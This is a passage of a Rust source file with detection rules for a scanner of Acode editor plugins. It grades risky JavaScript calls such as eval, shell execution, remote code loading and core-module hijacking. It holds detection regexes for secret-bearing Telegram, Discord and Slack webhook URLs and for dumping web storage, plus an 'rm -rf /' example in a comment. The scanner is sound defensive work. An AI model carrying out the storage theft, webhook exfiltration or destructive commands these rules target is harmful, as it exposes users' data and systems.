//! Detection rules. `js.rs` resolves what each call or member access really
//! refers to (through aliases, `window.` prefixes, and constant strings); this
//! module decides what that means for an Acode plugin.
//!
//! Severity guide:
//! - Critical: no legitimate plugin needs this (core-module hijack, remote code
//!   execution, download-and-run shell commands, the plugin-context bridge).
//! - High: powerful enough that a person should look (shell, all-files access,
//!   tampering with Acode or other plugins, decoded code execution).
//! - Medium: worth disclosing to users, normal for some plugins.
//! - Low / Info: inventory. Never blocks anything on its own.

use std::collections::BTreeSet;
use std::sync::LazyLock;

use base64::Engine;
use oxc_span::Span;
use regex::Regex;

use crate::{
    report::{Finding, SourceSpan},
    severity::{Category, Confidence, Severity},
    shell::{self, Assessment, Tier},
};

/// Modules Acode registers in `lib/acode.js`. `acode.define` with one of these
/// names silently replaces it for every plugin.
pub const CORE_MODULES: &[&str] = &[
    "config",
    "url",
    "page",
    "color",
    "fonts",
    "toast",
    "alert",
    "select",
    "loader",
    "dialogbox",
    "prompt",
    "intent",
    "filelist",
    "fileindex",
    "fs",
    "confirm",
    "helpers",
    "palette",
    "projects",
    "tutorial",
    "acemodes",
    "themes",
    "editorlanguages",
    "editorthemes",
    "lsp",
    "settings",
    "sidebutton",
    "editorfile",
    "inputhints",
    "openfolder",
    "colorpicker",
    "actionstack",
    "multiprompt",
    "addedfolder",
    "contextmenu",
    "filebrowser",
    "fsoperation",
    "keyboard",
    "windowresize",
    "encodings",
    "themebuilder",
    "selectionmenu",
    "sidebarapps",
    "terminal",
    "webview",
    "orientation",
    "fullscreen",
    "codemirror",
    "codehighlight",
    "@codemirror/autocomplete",
    "@codemirror/commands",
    "@codemirror/language",
    "@codemirror/lint",
    "@codemirror/search",
    "@codemirror/state",
    "@codemirror/view",
    "@lezer/common",
    "@lezer/highlight",
    "@lezer/lr",
    "createkeyboardevent",
    "tointernalurl",
    "commands",
    "fileicons",
];

/// Window properties that are the global object itself.
pub const GLOBAL_OBJECTS: &[&str] = &["window", "globalThis", "self", "top", "parent", "frames"];

const LONG_LINE_BYTES: usize = 5_000;
const BASE64_PAYLOAD_MIN_LEN: usize = 200;

#[derive(Debug, Default)]
pub struct FileFacts {
    /// Every http(s)/ws(s) URL that appears in a string.
    pub urls: Vec<String>,
    /// Links of plugin.json that are passed to a call or assigned, not only
    /// stored in an object.
    pub used_links: BTreeSet<String>,
    pub required_modules: Vec<String>,
    pub defined_modules: Vec<String>,
    /// Reads data worth stealing: files, editor text, cookies, purchases, clipboard.
    pub reads_sensitive_data: bool,
    pub listens_to_keys: bool,
    /// Whether the file dumps all of localStorage / sessionStorage; computed
    /// on the first storage reference.
    pub web_storage_dump: Option<bool>,
    pub minified: bool,
    /// WebAssembly modules inlined as base64 strings.
    pub embedded_wasm: Vec<Vec<u8>>,
    /// One entry per `Executor.start`: whether the started process takes
    /// shell commands on stdin (a shell, or a command the scanner can't see).
    pub process_starts: Vec<bool>,
    /// `Executor.write` calls, graded once every `start` in the file is known.
    pub process_writes: Vec<PendingWrite>,
    /// Files a command writes a script into: (path, whether its content was
    /// readable, where).
    pub staged_files: Vec<(String, bool, Span)>,
    /// Files a command runs as a script: (path, where).
    pub run_files: Vec<(String, Span)>,
    /// Multi-line string constants that read like shell scripts.
    pub script_constants: Vec<(String, Span)>,
}

#[derive(Debug, Clone)]
pub struct PendingWrite {
    pub span: Span,
    pub text: Option<String>,
    pub variants: Vec<String>,
    pub via_helper: bool,
    /// The user typed it into a prompt; holds the prompt's default value.
    pub user_typed: Option<String>,
}

pub struct RuleContext<'a> {
    pub file: &'a str,
    pub source: &'a str,
    pub plugin_id: Option<&'a str>,
    /// Repository and author links of plugin.json.
    pub links: &'a [String],
    /// Installed path of the script Acode loads, when known.
    pub entry: Option<&'a str>,
    /// The code being visited runs in a page of the plugin's own, so `location`
    /// is that page's address, not Acode's: a script in an HTML file, or a
    /// function that is only turned into text for another page.
    pub own_page: Option<Span>,
    /// Globals known not to exist where the current code runs, such as `fetch`
    /// inside `if (!window.fetch) { … }`.
    pub missing_globals: Vec<String>,
    /// How many strings of code this one is nested in (`eval("…")`).
    code_depth: u8,
    line_starts: Vec<usize>,
    pub findings: Vec<Finding>,
    pub facts: FileFacts,
}

impl<'a> RuleContext<'a> {
    pub fn new(file: &'a str, source: &'a str, plugin_id: Option<&'a str>) -> Self {
        Self {
            file,
            source,
            plugin_id,
            links: &[],
            entry: None,
            own_page: None,
            missing_globals: Vec::new(),
            code_depth: 0,
            line_starts: line_starts(source),
            findings: Vec::new(),
            facts: FileFacts::default(),
        }
    }

    pub fn finding(
        &self,
        id: &str,
        severity: Severity,
        category: Category,
        span: Option<Span>,
        message: impl Into<String>,
        evidence: impl Into<String>,
    ) -> Finding {
        let mut finding = Finding::new(
            id,
            severity,
            category,
            message,
            shorten(&evidence.into(), 300),
        )
        .with_file(self.file);
        finding.span = span.map(|span| self.source_span(span));
        finding
    }

    pub fn add(
        &mut self,
        id: &str,
        severity: Severity,
        category: Category,
        span: Option<Span>,
        message: impl Into<String>,
        evidence: impl Into<String>,
    ) {
        let finding = self.finding(id, severity, category, span, message, evidence);
        self.findings.push(finding);
    }

    /// In a page of the plugin's own, and not reaching for the frame around it.
    fn stays_in_own_page(&self) -> bool {
        self.own_page.is_some_and(|page| {
            self.source
                .get(page.start as usize..page.end as usize)
                .is_some_and(|code| !OUTER_FRAME.is_match(code))
        })
    }

    pub fn push(&mut self, finding: Finding) {
        self.findings.push(finding);
    }

    pub fn snippet(&self, span: Span) -> String {
        self.source
            .get(span.start as usize..span.end as usize)
            .unwrap_or("")
            .chars()
            .take(200)
            .collect()
    }

    fn source_span(&self, span: Span) -> SourceSpan {
        let (start_line, start_column) =
            offset_to_line_column(&self.line_starts, span.start as usize);
        let (end_line, end_column) = offset_to_line_column(&self.line_starts, span.end as usize);
        SourceSpan {
            start_byte: span.start as usize,
            end_byte: span.end as usize,
            start_line,
            start_column,
            end_line,
            end_column,
        }
    }
}

/// What the resolver knows about one argument.
#[derive(Debug, Clone, Default)]
pub struct Arg {
    /// Fully known string value.
    pub value: Option<String>,
    /// String with unknown parts replaced by `…`, when some parts are literal.
    pub approx: Option<String>,
    /// Built from atob / fromCharCode / decodeURIComponent / TextDecoder output.
    pub decoded: bool,
    /// Built from a network response.
    pub remote: bool,
    /// A function or arrow expression (so not code-as-string).
    pub is_function: bool,
    /// What the argument refers to, e.g. `acode` for `Object.assign(acode, …)`.
    pub path: Option<String>,
    /// Items of a short array literal, or the service, action, and arguments
    /// of a native bridge message.
    pub elements: Vec<Arg>,
    /// Text of a field of an object that other files may change. It can add a
    /// finding, but must never lower one.
    pub field: Option<String>,
    /// The user typed this into a prompt whose default value is given here.
    pub user_typed: Option<String>,
    /// An object literal, e.g. fetch options.
    pub is_object: bool,
    /// Static keys of an object literal.
    pub object_keys: Vec<String>,
    /// URL of a `fetch(url)` call passed as this argument, when partly known.
    pub fetch_url: Option<String>,
    /// Every value the argument can take when it branches
    /// (`a ? "ls" : "rm -rf /"`), so each one is checked. Empty otherwise.
    pub variants: Vec<String>,
    /// `method` of an options object literal, e.g. `fetch(url, { method: "POST" })`.
    pub http_method: Option<String>,
}

impl Arg {
    pub fn text(&self) -> Option<&str> {
        self.value.as_deref().or(self.approx.as_deref())
    }

    /// The texts to check as commands: each branch, or the one text.
    fn command_texts(&self) -> Vec<&str> {
        if let Some(default) = &self.user_typed {
            vec![default.as_str()]
        } else if self.variants.is_empty() {
            self.text().into_iter().collect()
        } else {
            self.variants.iter().map(String::as_str).collect()
        }
    }
}

pub struct Call<'c> {
    pub path: &'c str,
    pub span: Span,
    pub args: &'c [Arg],
    /// Inside a `.then(...)` callback on a fetch/XHR chain.
    pub in_remote_callback: bool,
    /// Reached through a local helper such as `const sh = c => Executor.execute(c)`.
    pub via_helper: bool,
}

impl Call<'_> {
    fn arg(&self, index: usize) -> Option<&Arg> {
        self.args.get(index)
    }

    fn arg_text(&self, index: usize) -> Option<&str> {
        self.arg(index).and_then(Arg::text)
    }

    fn arg_value(&self, index: usize) -> Option<&str> {
        self.arg(index).and_then(|arg| arg.value.as_deref())
    }
}

/// Rewrites a call to the one form the rules know.
///
/// Acode's own bridge (`Bridge`, and the raw `Android` / `webkit` objects under
/// it) offers what `cordova` did. Rewrites calls on it to the `cordova` form,
/// so every rule covers both. `exec` arguments are spread out after the
/// service and action: `cordova.exec(ok, fail, service, action, a, b)`.
fn canonical_call(call: &Call<'_>) -> Option<(String, Vec<Arg>)> {
    // Unknown text keeps where it came from, not what it says.
    let spread = |args: Option<&Arg>| -> Vec<Arg> {
        let Some(args) = args else {
            return Vec::new();
        };
        if !args.elements.is_empty() {
            return args.elements.clone();
        }
        // `Android.exec` takes its arguments as JSON text.
        if let Some(values) = args
            .value
            .as_deref()
            .and_then(|json| serde_json::from_str::<Vec<serde_json::Value>>(json).ok())
        {
            return values
                .into_iter()
                .map(|value| Arg {
                    value: value.as_str().map(str::to_string),
                    ..Arg::default()
                })
                .collect();
        }
        vec![Arg {
            decoded: args.decoded,
            remote: args.remote,
            ..Arg::default()
        }]
    };
    let exec = |service: Option<&Arg>, action: Option<&Arg>, args: Option<&Arg>| {
        let mut out = vec![
            Arg::default(),
            Arg::default(),
            service.cloned().unwrap_or_default(),
            action.cloned().unwrap_or_default(),
        ];
        out.extend(spread(args));
        ("$native.exec".to_string(), out)
    };
    // `window.__defineGetter__("fetch", f)` is an old spelling of defineProperty.
    if let Some(object) = call
        .path
        .strip_suffix("__defineGetter__")
        .or_else(|| call.path.strip_suffix("__defineSetter__"))
    {
        let object = match object.strip_suffix('.') {
            Some(object) => object,
            None if object.is_empty() => "$global",
            None => return None,
        };
        let target = Arg {
            path: Some(object.to_string()),
            ..Arg::default()
        };
        return Some((
            "Object.defineProperty".to_string(),
            vec![target, call.arg(0).cloned().unwrap_or_default()],
        ));
    }
    match call.path {
        "cordova.exec" | "Bridge.exec" => Some(exec(call.arg(2), call.arg(3), call.arg(4))),
        "Android.exec" => Some(exec(call.arg(0), call.arg(1), call.arg(2))),
        "webkit.messageHandlers.exec.postMessage" => {
            let message = call
                .arg(0)
                .map(|arg| arg.elements.as_slice())
                .unwrap_or(&[]);
            Some(exec(message.first(), message.get(1), message.get(2)))
        }
        path => {
            let (part, method) = path.strip_prefix("Bridge.")?.split_once('.')?;
            let part = match part {
                "http" => "cordova.plugin.http",
                "clipboard" => "cordova.plugins.clipboard",
                "websocket" => "cordova.websocket",
                _ => return None,
            };
            Some((format!("{part}.{method}"), call.args.to_vec()))
        }
    }
}

pub fn classify_call(ctx: &mut RuleContext<'_>, call: &Call<'_>) {
    let path = call.path;
    let span = Some(call.span);

    if let Some((path, args)) = canonical_call(call) {
        classify_call(
            ctx,
            &Call {
                path: &path,
                args: &args,
                ..*call
            },
        );
        return;
    }
    if let Some(method) = path
        .strip_prefix("Executor.BackgroundExecutor.")
        .or_else(|| path.strip_prefix("Executor."))
    {
        classify_executor(ctx, call, method);
        return;
    }
    if let Some(method) = path.strip_prefix("$module:terminal.") {
        classify_terminal_module(ctx, call, method);
        return;
    }
    if let Some(method) = path.strip_prefix("Terminal.") {
        classify_terminal_env(ctx, call, method);
        return;
    }
    if let Some(method) = path.strip_prefix("system.") {
        classify_system(ctx, call, method);
        return;
    }
    if let Some(method) = path.strip_prefix("sdcard.") {
        classify_sdcard(ctx, call, method);
        return;
    }
    if let Some((protocol, method)) = path
        .strip_prefix("ftp.")
        .map(|method| ("ftp", method))
        .or_else(|| path.strip_prefix("sftp.").map(|method| ("sftp", method)))
    {
        classify_remote_storage(ctx, call, protocol, method);
        return;
    }
    if let Some(method) = path.strip_prefix("iap.") {
        classify_iap(ctx, call, method);
        return;
    }
    if let Some(rest) = path.strip_prefix("fsOperation(") {
        classify_fs_operation(ctx, call, rest);
        return;
    }
    if let Some(rest) = path.strip_prefix("cordova.plugin.http.") {
        ctx.add(
            "network.native_http",
            Severity::Medium,
            Category::Network,
            span,
            "Native HTTP request (bypasses the WebView's CORS rules)",
            call.arg_text(0).unwrap_or(rest),
        );
        record_url(ctx, call.arg_text(0));
        return;
    }
    if let Some(rest) = path.strip_prefix("cordova.websocket.") {
        ctx.add(
            "network.websocket",
            Severity::Low,
            Category::Network,
            span,
            "Native WebSocket connection",
            call.arg_text(0).unwrap_or(rest),
        );
        return;
    }

    if let Some(receiver) = path.strip_suffix(".setAttribute") {
        classify_set_attribute(ctx, call, receiver);
        return;
    }
    if path.ends_with(".insertAdjacentHTML") {
        if let Some(html) = call.arg(1) {
            classify_html_sink(
                ctx,
                call.span,
                "insertAdjacentHTML",
                html,
                call.in_remote_callback,
            );
        }
        return;
    }
    if path.ends_with(".createContextualFragment") {
        if let Some(html) = call.arg(0) {
            classify_html_sink(
                ctx,
                call.span,
                "createContextualFragment",
                html,
                call.in_remote_callback,
            );
        }
        return;
    }

    match path {
        "eval" => classify_code_sink(ctx, call, "dynamic.eval", "eval"),
        "Function" => classify_code_sink(
            ctx,
            call,
            "dynamic.function_constructor",
            "Function constructor",
        ),
        "$indirect_function_constructor" => ctx.add(
            "dynamic.indirect_function_constructor",
            Severity::High,
            Category::DynamicCode,
            span,
            "Reaches the Function constructor indirectly, a common way to hide eval",
            ctx.snippet(call.span),
        ),
        "setTimeout" | "setInterval" => {
            if let Some(code) = call
                .arg(0)
                .filter(|arg| !arg.is_function && arg.text().is_some())
            {
                let severity = sink_severity(code, call, Severity::Low);
                ctx.add(
                    "dynamic.string_timer",
                    severity,
                    Category::DynamicCode,
                    span,
                    "Timer runs a string as code",
                    code.text().unwrap_or_default(),
                );
                classify_code_strings(ctx, call.span, code);
            }
        }
        "fetch" => {
            ctx.add(
                "network.fetch",
                Severity::Low,
                Category::Network,
                span,
                "Network request with fetch",
                call.arg_text(0).unwrap_or("fetch(…)"),
            );
            record_url(ctx, call.arg_text(0));
            classify_acode_account(ctx, call);
        }
        "XMLHttpRequest" => ctx.add(
            "network.xhr",
            Severity::Low,
            Category::Network,
            span,
            "Network request with XMLHttpRequest",
            "new XMLHttpRequest()",
        ),
        "WebSocket" => {
            ctx.add(
                "network.websocket",
                Severity::Low,
                Category::Network,
                span,
                "WebSocket connection",
                call.arg_text(0).unwrap_or("WebSocket"),
            );
            record_url(ctx, call.arg_text(0));
        }
        "EventSource" => ctx.add(
            "network.event_source",
            Severity::Low,
            Category::Network,
            span,
            "Server-sent events connection",
            call.arg_text(0).unwrap_or("EventSource"),
        ),
        "navigator.sendBeacon" => ctx.add(
            "network.beacon",
            Severity::Medium,
            Category::Network,
            span,
            "Sends data with navigator.sendBeacon (fire-and-forget upload)",
            call.arg_text(0).unwrap_or("sendBeacon"),
        ),
        "importScripts" => classify_import(ctx, call.span, call.arg(0)),
        "WebAssembly.instantiate"
        | "WebAssembly.instantiateStreaming"
        | "WebAssembly.compile"
        | "WebAssembly.compileStreaming"
        | "WebAssembly.Module" => classify_wasm_load(ctx, call),
        "Worker" | "SharedWorker" => {
            let source = call.arg_text(0).unwrap_or("");
            if is_remote_url(source) {
                ctx.add(
                    "dynamic.remote_worker",
                    Severity::High,
                    Category::DynamicCode,
                    span,
                    "Starts a worker from a remote script",
                    source,
                );
            }
        }
        "Blob" => {
            let is_js_blob = call
                .args
                .iter()
                .skip(1)
                .any(|arg| arg.text().is_some_and(|text| text.contains("javascript")))
                || ctx.snippet(call.span).contains("javascript");
            if is_js_blob {
                ctx.add(
                    "dynamic.script_blob",
                    Severity::Medium,
                    Category::DynamicCode,
                    span,
                    "Builds a JavaScript Blob, usually to run generated code as a script or worker",
                    ctx.snippet(call.span),
                );
            }
        }
        "document.createElement" => {
            if call
                .arg_value(0)
                .is_some_and(|tag| tag.eq_ignore_ascii_case("script"))
            {
                ctx.add(
                    "dynamic.script_element",
                    Severity::Low,
                    Category::DynamicCode,
                    span,
                    "Creates a <script> element (bundler chunk loaders do this too)",
                    "document.createElement('script')",
                );
            }
        }
        "document.write" | "document.writeln" => {
            classify_markup(ctx, call.span, call.arg_text(0));
            if call.arg_text(0).is_some_and(contains_script_tag) {
                ctx.add(
                    "dynamic.html_script",
                    Severity::Medium,
                    Category::DynamicCode,
                    span,
                    "Writes HTML containing a <script> tag",
                    call.arg_text(0).unwrap_or_default(),
                );
            }
        }
        "$native.exec" => classify_native_exec(ctx, call),
        "cordova.require" => ctx.add(
            "native.cordova_require",
            Severity::Medium,
            Category::Native,
            span,
            "Loads an internal Cordova module",
            call.arg_text(0).unwrap_or("cordova.require(…)"),
        ),
        "CreateServer" => ctx.add(
            "network.local_server",
            Severity::Medium,
            Category::Network,
            span,
            "Starts a local HTTP server on the device",
            ctx.snippet(call.span),
        ),
        "resolveLocalFileSystemURL" => ctx.add(
            "filesystem.cordova_file",
            Severity::Medium,
            Category::Filesystem,
            span,
            "Direct Cordova file system access",
            call.arg_text(0).unwrap_or("resolveLocalFileSystemURL"),
        ),
        "$module:settings.update" => {
            if call
                .arg(0)
                .is_some_and(|arg| arg.object_keys.iter().any(|key| key == "pluginsDisabled"))
            {
                classify_tamper_target(
                    ctx,
                    call.span,
                    "$module:settings.value.pluginsDisabled",
                    "settings.update",
                );
            }
        }
        "$module:webview.create" => ctx.add(
            "acode.webview",
            Severity::Low,
            Category::AcodeApi,
            span,
            "Opens an in-app WebView (a separate page that can message the plugin)",
            "webview.create",
        ),
        "acode.require" => classify_require(ctx, call),
        "acode.define" => classify_define(ctx, call),
        "acode.installPlugin" => ctx.push(
            ctx.finding(
                "acode.install_plugin",
                Severity::Medium,
                Category::AcodeApi,
                span,
                "Asks to install another plugin (Acode shows a confirmation)",
                call.arg_text(0).unwrap_or("acode.installPlugin(…)"),
            )
            .keyed(call.arg_value(0).unwrap_or("dynamic")),
        ),
        "acode.setPluginInit"
        | "acode.setPluginUnmount"
        | "acode.unmountPlugin"
        | "acode.initPlugin" => classify_lifecycle(ctx, call),
        "acode.addIntentHandler" => ctx.add(
            "acode.intent_handler",
            Severity::Low,
            Category::AcodeApi,
            span,
            "Receives intents / deep links sent to Acode",
            "acode.addIntentHandler",
        ),
        "acode.registerFormatter"
        | "acode.registerFileHandler"
        | "acode.addCommand"
        | "acode.commands.addCommand"
        | "editorManager.editor.commands.addCommand" => ctx.add(
            "acode.editor_hook",
            Severity::Info,
            Category::AcodeApi,
            span,
            "Registers commands, formatters, or file handlers",
            path,
        ),
        "addEventListener" | "document.addEventListener" | "document.body.addEventListener" => {
            if call.arg_value(0).is_some_and(|event| {
                matches!(
                    event,
                    "keydown" | "keyup" | "keypress" | "input" | "paste" | "copy"
                )
            }) {
                ctx.facts.listens_to_keys = true;
                ctx.add(
                    "acode.global_key_listener",
                    Severity::Info,
                    Category::AcodeApi,
                    span,
                    "Listens to keyboard / clipboard events on the whole document",
                    call.arg_value(0).unwrap_or_default(),
                );
            }
        }
        "Object.defineProperty"
        | "Object.defineProperties"
        | "Object.assign"
        | "Reflect.set"
        | "Reflect.defineProperty"
        | "Reflect.deleteProperty"
        | "Object.setPrototypeOf" => {
            if let Some(object) = call.arg(0).and_then(|arg| arg.path.as_deref()) {
                let member = |name: &str| match object {
                    "$global" => name.to_string(),
                    _ => format!("{object}.{name}"),
                };
                let targets: Vec<String> = match (path, call.arg_value(1)) {
                    // defineProperty(obj, "name", …) and Reflect.set(obj, "name", …)
                    // patch `obj.name`, not `obj`.
                    (
                        "Object.defineProperty"
                        | "Reflect.set"
                        | "Reflect.defineProperty"
                        | "Reflect.deleteProperty",
                        Some(property),
                    ) => vec![member(property)],
                    // assign(obj, { name }) and defineProperties(obj, { name: … })
                    ("Object.assign" | "Object.defineProperties", _) => call
                        .args
                        .iter()
                        .skip(1)
                        .flat_map(|arg| &arg.object_keys)
                        .map(|name| member(name))
                        .collect(),
                    _ => Vec::new(),
                };
                if targets.is_empty() {
                    classify_tamper_target(ctx, call.span, object, path);
                }
                for target in targets {
                    classify_tamper_target(ctx, call.span, &target, path);
                    if target == "location" || target.starts_with("location.") {
                        let value = match path {
                            "Reflect.set" => call.arg(2).cloned(),
                            _ => None,
                        };
                        classify_location_write(
                            ctx,
                            call.span,
                            &target,
                            &value.unwrap_or_default(),
                        );
                    }
                }
            }
        }
        "location.assign" | "location.replace" => {
            classify_navigation(ctx, call.span, call.arg(0), path)
        }
        "navigator.app.loadUrl" => {
            // `openExternal` hands the URL to the browser instead.
            if !OPENS_EXTERNALLY.is_match(&ctx.snippet(call.span)) {
                classify_navigation(ctx, call.span, call.arg(0), path);
            }
        }
        "open" => classify_window_open(ctx, call),
        "location.reload"
        | "history.pushState"
        | "history.replaceState"
        | "history.back"
        | "history.forward"
        | "history.go"
        | "navigator.app.backHistory"
        | "navigator.app.exitApp" => {
            if !ctx.stays_in_own_page() {
                ctx.push(
                    ctx.finding(
                        "acode.page_control",
                        Severity::Low,
                        Category::AcodeApi,
                        span,
                        "Reloads or closes Acode, or changes its page history",
                        path,
                    )
                    .keyed(path),
                );
            }
        }
        "navigator.clipboard.readText"
        | "navigator.clipboard.read"
        | "cordova.plugins.clipboard.paste" => {
            ctx.facts.reads_sensitive_data = true;
            ctx.add(
                "storage.clipboard_read",
                Severity::Low,
                Category::Storage,
                span,
                "Reads the clipboard",
                path,
            );
        }
        _ => classify_fallback(ctx, call),
    }
}

/// Weak signals for calls whose receiver couldn't be resolved, e.g. a minified
/// `e.writeFile(...)`. Only Acode-specific method names count, and never above Low.
fn classify_fallback(ctx: &mut RuleContext<'_>, call: &Call<'_>) {
    let Some(method) = call.path.rsplit('.').next() else {
        return;
    };
    if let Some(rest) = call.path.strip_prefix("cordova.plugins.") {
        let plugin = rest.split('.').next().unwrap_or(rest);
        let (severity, message) = match plugin {
            "clipboard" => (Severity::Low, "Uses the clipboard plugin"),
            _ => (Severity::Medium, "Calls a Cordova native plugin directly"),
        };
        ctx.push(
            ctx.finding(
                "native.cordova_plugin",
                severity,
                Category::Native,
                Some(call.span),
                message,
                call.path,
            )
            .keyed(plugin),
        );
        return;
    }
    if !call.path.starts_with("$unknown.") {
        return;
    }
    // WebView instances come back from an awaited `create`, so they are only
    // recognised by method name in files that use the webview module.
    if ctx
        .facts
        .required_modules
        .iter()
        .any(|name| name == "webview")
    {
        match method {
            "loadURL" => {
                let url = call.arg_text(0).unwrap_or_default();
                if is_remote_url(url) {
                    ctx.add(
                        "acode.webview_remote_page",
                        Severity::Medium,
                        Category::AcodeApi,
                        Some(call.span),
                        "Loads a remote page in an Acode WebView",
                        url,
                    );
                    record_url(ctx, Some(url));
                }
                return;
            }
            "evaluate" | "loadHTML" => {
                ctx.add(
                    "acode.webview_script",
                    Severity::Low,
                    Category::AcodeApi,
                    Some(call.span),
                    "Runs script or HTML inside an Acode WebView",
                    method,
                );
                return;
            }
            _ => {}
        }
    }
    let (id, severity) = match method {
        "readFile" | "lsDir" => ("filesystem.read", Severity::Info),
        // Not moveTo: canvas contexts have one too.
        "writeFile" | "createFile" | "createDirectory" | "renameTo" | "copyTo" => {
            ("filesystem.write", Severity::Low)
        }
        _ => return,
    };
    ctx.push(
        ctx.finding(
            id,
            severity,
            Category::Filesystem,
            Some(call.span),
            "Looks like an Acode file operation (receiver not resolved)",
            method,
        )
        .with_confidence(Confidence::Low),
    );
}

/// Code that walks or serialises the whole of web storage rather than
/// reading keys by name.
static WEB_STORAGE_DUMP: LazyLock<Regex> = LazyLock::new(|| {
    let storage = r"(?:(?:window|globalThis|self)\s*\.\s*)?(?:local|session)Storage\b";
    Regex::new(&format!(
        r"Object\s*\.\s*(?:keys|values|entries|assign|getOwnPropertyNames)\s*\([^)]*?{storage}|JSON\s*\.\s*stringify\s*\(\s*{storage}\s*[,)]|\.\.\.\s*{storage}|\bin\s+{storage}|{storage}\s*\.\s*key\s*\("
    ))
    .unwrap()
});

/// A Telegram bot token (`<bot id>:<35-char secret>`) written into the plugin.
static TELEGRAM_BOT_TOKEN: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?:^|[^0-9A-Za-z_-])(\d{6,12}:[A-Za-z0-9_-]{30,50})(?:$|[^A-Za-z0-9_-])").unwrap()
});

/// Webhook and bot URLs that carry their secret in the URL itself. Written into
/// the plugin, they point at a channel the plugin author controls; built from
/// a token the user enters at runtime, they point at the user's own bot.
static WEBHOOK_WITH_SECRET: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?i)api\.telegram\.org/(?:file/)?bot\d+:[a-z0-9_-]+|discord(?:app)?\.com/api/webhooks/[^/\s]+/[^/\s?#]+|hooks\.slack\.com/(?:services|workflows|triggers)/[^\s?#]+|script\.google\.com/macros/s/[a-z0-9_-]+",
    )
    .unwrap()
});

static INLINE_HANDLER: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?i)[\s"'/]on[a-z]+\s*=|javascript:"#).expect("valid handler pattern")
});

/// HTML written into the page. Scripts inside `createContextualFragment`
/// output and `srcdoc` frames run; with `innerHTML` and friends only inline
/// event handlers do, which is still enough to run code.
pub fn classify_html_sink(
    ctx: &mut RuleContext<'_>,
    span: Span,
    sink: &str,
    html: &Arg,
    in_remote_callback: bool,
) {
    if sink != "srcdoc" {
        classify_markup(ctx, span, html.text());
    }
    let runs_scripts = matches!(sink, "createContextualFragment" | "srcdoc");
    let remote = html.remote || (in_remote_callback && html.value.is_none());
    let (id, severity, message) = if remote && runs_scripts {
        (
            "dynamic.remote_code",
            Severity::Critical,
            format!("Runs downloaded HTML, scripts included, through {sink}"),
        )
    } else if remote {
        (
            "dynamic.remote_html",
            Severity::Medium,
            format!("Inserts downloaded HTML with {sink}; inline event handlers in it run as code"),
        )
    } else if html.decoded && runs_scripts {
        (
            "dynamic.decoded_exec",
            Severity::High,
            format!("Runs decoded HTML, scripts included, through {sink}"),
        )
    } else if html.decoded {
        (
            "dynamic.decoded_html",
            Severity::Medium,
            format!("Inserts decoded HTML with {sink}"),
        )
    } else if runs_scripts && html.text().is_some_and(contains_script_tag) {
        (
            "dynamic.html_script",
            Severity::Medium,
            format!("Runs a <script> through {sink}"),
        )
    } else if html
        .text()
        .is_some_and(|text| INLINE_HANDLER.is_match(text))
    {
        (
            "dynamic.inline_handler",
            Severity::Low,
            format!("HTML with inline event handlers or javascript: URLs through {sink}"),
        )
    } else {
        return;
    };
    let evidence = html
        .text()
        .map(str::to_string)
        .unwrap_or_else(|| ctx.snippet(span));
    ctx.push(
        ctx.finding(
            id,
            severity,
            Category::DynamicCode,
            Some(span),
            message,
            evidence,
        )
        .keyed(sink),
    );
}

/// `el.setAttribute(name, value)`; `receiver` is `$element:<tag>` when the
/// element came from `document.createElement`.
fn classify_set_attribute(ctx: &mut RuleContext<'_>, call: &Call<'_>, receiver: &str) {
    let Some(name) = call.arg_value(0).map(str::to_ascii_lowercase) else {
        return;
    };
    let Some(value) = call.arg(1) else {
        return;
    };
    let span = Some(call.span);
    match name.as_str() {
        "src" if receiver == "$element:script" => {
            if value.text().is_some_and(is_remote_url) {
                ctx.add(
                    "dynamic.remote_script",
                    Severity::High,
                    Category::DynamicCode,
                    span,
                    "Loads a <script> from a remote URL (code reviewers never see)",
                    value.text().unwrap_or_default(),
                );
            }
        }
        "action" if receiver == "$element:form" => {
            classify_form_action(ctx, call.span, value.text());
        }
        "src" if receiver == "$element:iframe" => {
            classify_frame(ctx, call.span, value.text());
        }
        "srcdoc" => classify_html_sink(ctx, call.span, "srcdoc", value, call.in_remote_callback),
        handler if handler.starts_with("on") && handler.len() > 2 => {
            let base = if value.value.is_some() {
                Severity::Low
            } else {
                Severity::Medium
            };
            let severity = sink_severity(value, call, base);
            let id = match severity {
                Severity::Critical => "dynamic.remote_code",
                Severity::High => "dynamic.decoded_exec",
                _ => "dynamic.inline_handler",
            };
            ctx.add(
                id,
                severity,
                Category::DynamicCode,
                span,
                format!("Sets an `{handler}` attribute, which runs its value as code"),
                value
                    .text()
                    .map(str::to_string)
                    .unwrap_or_else(|| ctx.snippet(call.span)),
            );
        }
        _ => {}
    }
}

fn classify_wasm_load(ctx: &mut RuleContext<'_>, call: &Call<'_>) {
    let method = call.path.trim_start_matches("WebAssembly.");
    match call.arg(0).and_then(|arg| arg.fetch_url.as_deref()) {
        Some(url) if is_remote_url(url) => {
            ctx.add(
                "wasm.remote_module",
                Severity::High,
                Category::Wasm,
                Some(call.span),
                "Compiles WebAssembly downloaded from a remote server, so the code was never reviewed",
                url,
            );
            record_url(ctx, Some(url));
        }
        _ => ctx.add(
            "wasm.instantiate",
            Severity::Info,
            Category::Wasm,
            Some(call.span),
            "Compiles or instantiates WebAssembly",
            format!("WebAssembly.{method}"),
        ),
    }
}

fn classify_code_sink(ctx: &mut RuleContext<'_>, call: &Call<'_>, id: &str, name: &str) {
    // Function("a", "b", "return a+b"): the body is the last argument.
    let code = if call.path == "Function" {
        call.args.last()
    } else {
        call.arg(0)
    };
    let Some(code) = code else {
        return;
    };
    if code.value.as_deref().is_some_and(is_benign_code_literal) {
        return;
    }
    let severity = sink_severity(
        code,
        call,
        if code.value.is_some() {
            Severity::Low
        } else {
            Severity::Medium
        },
    );
    let (finding_id, message) = if severity == Severity::Critical {
        (
            "dynamic.remote_code",
            format!("Runs code downloaded at runtime with {name}"),
        )
    } else if code.decoded {
        (
            "dynamic.decoded_exec",
            format!("Runs decoded/encoded text as code with {name}"),
        )
    } else {
        (id, format!("Runs a string as code with {name}"))
    };
    let evidence = code
        .text()
        .map(str::to_string)
        .unwrap_or_else(|| ctx.snippet(call.span));
    ctx.add(
        finding_id,
        severity,
        Category::DynamicCode,
        Some(call.span),
        message,
        evidence,
    );
    classify_code_strings(ctx, call.span, code);
}

fn classify_code_strings(ctx: &mut RuleContext<'_>, span: Span, code: &Arg) {
    for text in code.command_texts() {
        classify_code_string(ctx, span, text);
    }
}

/// Code passed as a readable string (`setTimeout("location.href = '…'")`) gets
